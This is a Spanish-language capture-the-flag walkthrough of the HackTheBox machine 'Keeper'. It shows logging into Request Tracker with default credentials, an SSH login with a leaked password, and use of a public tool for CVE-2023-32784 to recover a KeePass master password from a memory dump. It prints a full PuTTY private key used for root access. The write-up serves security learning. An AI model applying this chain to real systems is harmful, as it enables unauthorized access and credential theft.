## Resumen ejecutivo

La máquina Keeper expone dos servicios: SSH (puerto 22, OpenSSH 8.9p1 sobre Ubuntu) y HTTP (puerto 80, nginx 1.18.0). El vector de acceso inicial parte de un panel de inicio de sesión de Request Tracker (RT) 4.4.4, un sistema de gestión de tickets obsoleto y afectado por múltiples vulnerabilidades conocidas; probando las credenciales por defecto `root:password`, típicas de instalaciones automatizadas sin configurar, se obtiene acceso al panel de administración. Dentro de la sección Admin/Users se identifica un segundo usuario, `lnorgaard`, cuya descripción de perfil filtra la contraseña inicial `Welcome2023!`; con estas credenciales (`lnorgaard:Welcome2023!`) se logra acceder al sistema vía SSH. En la post-explotación, dentro del directorio personal de `lnorgaard`, se encuentra el comprimido `RT30000.zip`, que contiene un volcado de memoria completo del proceso de KeePass (`KeePassDumpFull.dmp`) y una base de datos de contraseñas cifrada en formato KDBX (`passcodes.kdbx`). Analizando el volcado con `minidump-stackwalk` se identifica la versión KeePass 2.53.1.0, vulnerable a `CVE-2023-32784` (exposición de la contraseña maestra en memoria de proceso); usando la herramienta de vdohney `keepass-password-dumper` se recupera casi la totalidad de la contraseña maestra, salvo su primer carácter, el cual se determina al reconocer que la cadena corresponde a un postre tradicional danés, acorde a la nacionalidad del usuario `lnorgaard`. Al abrir `passcodes.kdbx` se encuentra una clave privada SSH en formato PuTTY (`.ppk`) guardada en el campo de notas de la entrada `root` de `keeper.htb`; convirtiéndola a formato OpenSSH con `puttygen` se logra iniciar sesión directamente como `root` vía SSH. La dificultad **Fácil** asignada responde a que, pese al número de pasos, cada uno se basa en técnicas bien documentadas: credenciales por defecto, una contraseña filtrada en texto plano y la explotación de un CVE público con una herramienta de recuperación ya disponible.

| Creador | Nombre de la máquina | Dificultad | Plataforma |
| --- | --- | --- | --- |
| knightmare | Keeper | Fácil | HTB |

## Hosts discovery (descubrimiento de hosts)

![](imagenes/1.png)

## Enumeración

```bash
# Nmap 7.993 scan initiated Sun Dec 27 15:08:53 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 10.129.229.41
Nmap scan report for 10.129.229.41
Host is up, received user-set (0.21s latency).
Scanned at 2026-12-27 15:08:54 -03 for 13s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 35:39:d4:39:40:4b:1f:61:86:dd:7c:37:bb:4b:98:9e (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBKHZRUyrg9VQfKeHHT6CZwCwu9YkJosNSLvDmPM9EC0iMgHj7URNWV3LjJ00gWvduIq7MfXOxzbfPAqvm2ahzTc=
|   256 1a:e9:72:be:8b:b1:05:d5:ef:fe:dd:80:d8:ef:c0:66 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBe5w35/5klFq1zo5vISwwbYSVy1Zzy+K9ZCt0px+goO
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Dec 27 15:09:07 2026 -- 1 IP address (1 host up) scanned in 13.87 seconds

```

| Vector | Servicio (Puerto) | Versión                          | Qué permite | Qué intentar | Notas |
| ------ | ----------------- | ------------------------------------ | ----------- | ------------ | ----- |
| 1      | ssh (22)          | OpenSSH 8.9p1 Ubuntu 3ubuntu0.3   |             |              |       |
| 2      | http (80)         | nginx 1.18.0                      |             |              |       |

### HTTP

Al acceder a la web, se observa lo siguiente:

![](imagenes/2.png)

Al acceder, podemos ver que este panel de inicio de sesión corresponde a `Request Tracker` **(RT)** en su versión **4.4.4**, un sistema de gestión de tickets y seguimiento de solicitudes de código abierto desarrollado por `Best Practical Solutions`

![](imagenes/3.png)

Request Tracker **(RT) 4.4.4** es una versión obsoleta, afectada por múltiples vulnerabilidades críticas y de alta severidad de exposición de información, **Cross-Site Scripting (XSS)** e inyección.

Aparte de lo mencionado anteriormente, en las instalaciones automatizadas se suelen mantener las credenciales por defecto `root:password`; con estas credenciales podemos acceder al panel de gestión de **Request Tracker**

![](imagenes/4.png)

## Explotación

Al entrar al apartado de **Admin** y **Users** puedo ver que, aparte del usuario `root`, existe un usuario llamado `lnorgaard`.
Si entramos a su perfil y leemos su descripción, podemos ver lo siguiente: `New user. Initial password set to Welcome2023!`

![](imagenes/5.png)

Si probamos las credenciales `lnorgaard:Welcome2023!` en **SSH**, podemos ver que conseguimos acceso a la máquina

```
lnorgaard@keeper:~$ whoami ; hostname -I 
lnorgaard
10.129.229.41 
```

## Post Explotación

Al entrar, lo primero que podemos ver estando en el directorio personal de `lnorgaard` son 2 archivos: la flag `user.txt` y un comprimido `RT30000.zip`

```bash
-rw-r--r-- 1 root root      87391651 Dec 27 20:00 RT30000.zip
-rw-r----- 1 root lnorgaard       33 Dec 27 18:26 user.txt
```

Primero, transfiero el archivo a mi máquina mediante un servidor HTTP simple usando `python3`.
Luego procedo a descomprimir el archivo `RT30000.zip`, consiguiendo así los siguientes archivos:

```bash
❯ unzip RT30000.zip 
Archive:  RT30000.zip
  inflating: KeePassDumpFull.dmp     
 extracting: passcodes.kdbx     
```

El archivo **`KeePassDumpFull.dmp`** es un volcado de memoria completo del proceso de KeePass, mientras que **`passcodes.kdbx`** es una base de datos cifrada de contraseñas en formato **KDBX**, para la cual es necesaria una contraseña maestra para poder leerla

## Escalada de privilegios

### KeePass 2.53.1.0 - CVE-2023-32784

Lo primero que hago luego de extraer los archivos es ejecutar el comando `file` sobre `KeePassDumpFull.dmp` para determinar el tipo de contenido

```bash
❯ file KeePassDumpFull.dmp
KeePassDumpFull.dmp: Mini DuMP crash report, 16 streams, Fri May 19 13:46:21 2023, 0x1806 type
```

Para leer el contenido, usé el siguiente comando:

```
❯ minidump-stackwalk KeePassDumpFull.dmp >> KeepassDUmp.txt
```

Al leer el output de `minidump-stackwalk` podemos ver la versión de **KeePass**, siendo esta la 2.53.1.0 (`KeePass.exe 2.53.1.0`); esta versión es vulnerable de forma confirmada a **CVE-2023-32784** (exposición de la contraseña maestra en memoria), lo que nos permitirá leer `passcodes.kdbx`

Para poder descubrir la contraseña usaremos la siguiente herramienta de [vdohney](https://github.com/vdohney/keepass-password-dumper), para eso clonaremos el repositorio:

```
git clone https://github.com/vdohney/keepass-password-dumper
cd keepass-password-dumper
```
#### ¿Cómo funciona CVE-2023-32784?

Esta vulnerabilidad afecta a KeePass 2.x (< 2.54) y no radica en la criptografía del formato KDBX, sino en el control de texto personalizado `SecureTextBoxEx` que maneja el campo de la contraseña maestra:

1. **Protección XOR omitida:** Aunque KeePass intenta proteger la contraseña en memoria usando una máscara XOR (*two-state XOR'd buffer*), al renderizar los caracteres enmascarados (`●`) crea internamente una cadena temporal en .NET por cada carácter tecleado.
2. **Persistencia en memoria:** Estos fragmentos no pasan por la protección XOR y, debido al funcionamiento del *garbage collector* de .NET, permanecen en la memoria del proceso (y en volcados `.dmp`) sin limpiarse de inmediato.
3. **Reconstrucción:** Al analizar el volcado, la herramienta localiza estos fragmentos residuales y los ordena según su posición relativa en el buffer para reconstruir casi toda la contraseña en texto plano.


Luego la ejecutamos:

```
❯ DOTNET_ROLL_FORWARD=LatestMajor dotnet run -- ../KeePassDumpFull.dmp
assword candidates (character positions):
Unknown characters are displayed as "●"
1.:	    ●
2.:	    ø, Ï, ,, l, `, -, ', ], §, A, I, :, =, _, c, M, 
3.:	    d, 
4.:	    g, 
5.:	    r, 
6.:	    ø, 
7.:	    d, 
8.:	     , 
9.:	    m, 
10.:	e, 
11.:	d, 
12.:	, 
13.:	f, 
14.:	l, 
15.:	ø, 
16.:	d, 
17.:	e, 
Combined: ●{ø, Ï, ,, l, `, -, ', ], §, A, I, :, =, _, c, M}dgrød med fløde
```

La herramienta nos entrega la contraseña incompleta, pero esto no es suficiente para determinarla por completo.

Si buscamos en Google, podemos ver que se trata de un postre tradicional danés, acorde a la nacionalidad del usuario **lnorgaard**

![](imagenes/6.png)

Al explorar `passcodes.kdbx` me topo con una **clave privada SSH en formato PuTTY (.ppk)**, guardada en el campo de notas de la entrada `root` de `keeper.htb (Ticketing Server)`. Es extremadamente valioso: en muchas máquinas de HTB, el login SSH de `root` (o de un usuario clave) está configurado para aceptar solo autenticación por clave pública, no contraseña — así que esta `.ppk` es probablemente la única forma de entrar como ese usuario.

![](imagenes/7.png)

Lo primero que hago es pasarla a un archivo `.txt` para poder transformarla luego a un formato OpenSSH

```bash
❯ echo "PuTTY-User-Key-File-3: ssh-rsa                  
Encryption: none
Comment: rsa-key-20230519
Public-Lines: 6
AAAAB3NzaC1yc2EAAAADAQABAAABAQCnVqse/hMswGBRQsPsC/EwyxJvc8Wpul/D
8riCZV30ZbfEF09z0PNUn4DisesKB4x1KtqH0l8vPtRRiEzsBbn+mCpBLHBQ+81T
EHTc3ChyRYxk899PKSSqKDxUTZeFJ4FBAXqIxoJdpLHIMvh7ZyJNAy34lfcFC+LM
Cj/c6tQa2IaFfqcVJ+2bnR6UrUVRB4thmJca29JAq2p9BkdDGsiH8F8eanIBA1Tu
FVbUt2CenSUPDUAw7wIL56qC28w6q/qhm2LGOxXup6+LOjxGNNtA2zJ38P1FTfZQ
LxFVTWUKT8u8junnLk0kfnM4+bJ8g7MXLqbrtsgr5ywF6Ccxs0Et
Private-Lines: 14
AAABAQCB0dgBvETt8/UFNdG/X2hnXTPZKSzQxxkicDw6VR+1ye/t/dOS2yjbnr6j
oDni1wZdo7hTpJ5ZjdmzwxVCChNIc45cb3hXK3IYHe07psTuGgyYCSZWSGn8ZCih
kmyZTZOV9eq1D6P1uB6AXSKuwc03h97zOoyf6p+xgcYXwkp44/otK4ScF2hEputY
f7n24kvL0WlBQThsiLkKcz3/Cz7BdCkn+Lvf8iyA6VF0p14cFTM9Lsd7t/plLJzT
VkCew1DZuYnYOGQxHYW6WQ4V6rCwpsMSMLD450XJ4zfGLN8aw5KO1/TccbTgWivz
UXjcCAviPpmSXB19UG8JlTpgORyhAAAAgQD2kfhSA+/ASrc04ZIVagCge1Qq8iWs
OxG8eoCMW8DhhbvL6YKAfEvj3xeahXexlVwUOcDXO7Ti0QSV2sUw7E71cvl/ExGz
in6qyp3R4yAaV7PiMtLTgBkqs4AA3rcJZpJb01AZB8TBK91QIZGOswi3/uYrIZ1r
SsGN1FbK/meH9QAAAIEArbz8aWansqPtE+6Ye8Nq3G2R1PYhp5yXpxiE89L87NIV
09ygQ7Aec+C24TOykiwyPaOBlmMe+Nyaxss/gc7o9TnHNPFJ5iRyiXagT4E2WEEa
xHhv1PDdSrE8tB9V8ox1kxBrxAvYIZgceHRFrwPrF823PeNWLC2BNwEId0G76VkA
AACAVWJoksugJOovtA27Bamd7NRPvIa4dsMaQeXckVh19/TF8oZMDuJoiGyq6faD
AF9Z7Oehlo1Qt7oqGr8cVLbOT8aLqqbcax9nSKE67n7I5zrfoGynLzYkd3cETnGy
NNkjMjrocfmxfkvuJ7smEFMg7ZywW7CBWKGozgz67tKz9Is=
Private-MAC: b0a0fd2edf4f0e557200121aa673732c9e76750739db05adc3ab65ec34c55cb0" > ssh-key.txt
```

Ahora la transformo a OpenSSH y le doy permisos

```
❯ puttygen ssh-key -O private-openssh -o keeper-root.key
  chmod 600 keeper-root.key
```

Luego solo queda entrar como `root` por SSH

```
❯ ssh -i keeper-root.key root@$ip

root@keeper:~# whoami ; hostname -I
root
10.129.229.41
```
